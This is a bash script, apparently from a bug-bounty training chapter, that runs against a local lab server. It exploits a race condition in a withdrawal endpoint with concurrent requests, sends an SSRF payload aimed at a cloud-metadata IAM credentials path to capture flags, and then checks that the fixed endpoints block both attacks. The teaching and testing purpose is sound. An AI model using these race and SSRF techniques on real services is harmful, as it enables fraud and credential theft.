#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8626
BASE="http://127.0.0.1:${PORT}"
FAILURES=0

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 26 Bug Bounty Range: Automated Proof of Concept"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local range on ${BASE}..."
    go run "${DIR}/cmd/range" > /tmp/bounty-range.log 2>&1 &
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo ""
echo "=== 1. Exploiting TOCTOU Race Condition on /v0/withdraw ==="
echo "Initial balance: \$10. Firing 10 concurrent \$10 withdrawals..."

FLAG=""
RACE_HIT=0
for attempt in {1..8}; do
    curl -s -X POST "${BASE}/reset" >/dev/null
    rm -f /tmp/race-out.txt
    PIDS=""
    for i in {1..10}; do
        curl -s -X POST "${BASE}/v0/withdraw" -H "Content-Type: application/json" -d '{"amount": 10}' >> /tmp/race-out.txt &
        PIDS="$PIDS $!"
    done
    wait $PIDS

    FLAG=$(grep -o 'FLAG{[^"]*}' /tmp/race-out.txt | head -n 1 || true)
    if [ -n "$FLAG" ]; then
        RACE_HIT=1
        echo "  attempt ${attempt}: race window hit."
        break
    fi
    echo "  attempt ${attempt}: race window missed (scheduler timing); retrying..."
done
rm -f /tmp/race-out.txt

if [ "${RACE_HIT}" -eq 1 ]; then
    echo ">> Exploit successful! Captured Race Flag: ${FLAG}"
    VERIFY_RACE=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=race" --data-urlencode "flag=${FLAG}")
    echo ">> Verification Result: ${VERIFY_RACE}"
    if ! printf '%s' "${VERIFY_RACE}" | grep -q '"solved":true'; then
        echo "Error: race flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: race condition did not trigger across 8 attempts"
    FAILURES=$((FAILURES+1))
fi

# The verifier must reject a bogus flag
BOGUS_RACE=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=race" --data-urlencode "flag=FLAG{bogus}")
if printf '%s' "${BOGUS_RACE}" | grep -q '"solved":false'; then
    echo ">> Verifier sanity check: bogus flag rejected."
else
    echo "Error: verifier accepted a bogus flag: ${BOGUS_RACE}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 2. Testing Atomic Fix on /v1/withdraw ==="
curl -s -X POST "${BASE}/reset" >/dev/null
echo "Initial balance: \$10. Firing 10 concurrent \$10 withdrawals against /v1/withdraw..."
rm -f /tmp/v1-status.txt
PIDS=""
for i in {1..10}; do
    curl -s -o /dev/null -w "%{http_code}\n" -X POST "${BASE}/v1/withdraw" -H "Content-Type: application/json" -d '{"amount": 10}' >> /tmp/v1-status.txt &
    PIDS="$PIDS $!"
done
wait $PIDS
echo "Status codes received (expecting exactly one 200 and nine 400s):"
sort /tmp/v1-status.txt | uniq -c

OK_COUNT=$(grep -c '^200$' /tmp/v1-status.txt || true)
BAD_COUNT=$(grep -c '^400$' /tmp/v1-status.txt || true)
TOTAL_COUNT=$(wc -l < /tmp/v1-status.txt | tr -d ' ')
rm -f /tmp/v1-status.txt

if [ "${OK_COUNT}" -eq 1 ] && [ "${BAD_COUNT}" -eq 9 ] && [ "${TOTAL_COUNT}" -eq 10 ]; then
    echo ">> Fix verified: the atomic lock serialized the withdrawals (1 success, 9 insufficient-balance rejections)."
else
    echo "Error: expected exactly one 200 and nine 400s, got ${OK_COUNT} x 200, ${BAD_COUNT} x 400, ${TOTAL_COUNT} total"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 3. Exploiting SSRF into Cloud Metadata on /v0/fetch ==="
SSRF_URL="${BASE}/latest/meta-data/iam/security-credentials/production-role"
echo "Sending SSRF payload targeting: ${SSRF_URL}..."
RESP=$(curl -s -X POST "${BASE}/v0/fetch" -H "Content-Type: application/json" -d "{\"url\":\"${SSRF_URL}\"}")
FLAG=$(printf '%s' "${RESP}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -n "$FLAG" ]; then
    echo ">> Exploit successful! Captured SSRF Flag: ${FLAG}"
    VERIFY_SSRF=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=ssrf" --data-urlencode "flag=${FLAG}")
    echo ">> Verification Result: ${VERIFY_SSRF}"
    if ! printf '%s' "${VERIFY_SSRF}" | grep -q '"solved":true'; then
        echo "Error: SSRF flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: SSRF payload did not return the metadata credentials: ${RESP}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 4. Testing SSRF Guard on /v1/fetch ==="
echo "Targeting loopback metadata endpoint on guarded /v1/fetch..."
V1_FETCH_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v1/fetch" -H "Content-Type: application/json" -d "{\"url\":\"${SSRF_URL}\"}")
echo "HTTP status for loopback target: ${V1_FETCH_STATUS} (expected 403 Forbidden)"
if [ "${V1_FETCH_STATUS}" -eq 403 ]; then
    echo ">> Fix verified: the safe dialer resolved the loopback IP and blocked the connection."
else
    echo "Error: expected 403 from the guarded fetcher, got ${V1_FETCH_STATUS}"
    FAILURES=$((FAILURES+1))
fi

echo ""
if [ "${FAILURES}" -ne 0 ]; then
    echo "════════════════════════════════════════════════════════════════"
    echo " Chapter 26 checks FAILED: ${FAILURES} failure(s)."
    echo "════════════════════════════════════════════════════════════════"
    exit 1
fi

echo "════════════════════════════════════════════════════════════════"
echo " All local bounty range checks passed."
echo "════════════════════════════════════════════════════════════════"
exit 0
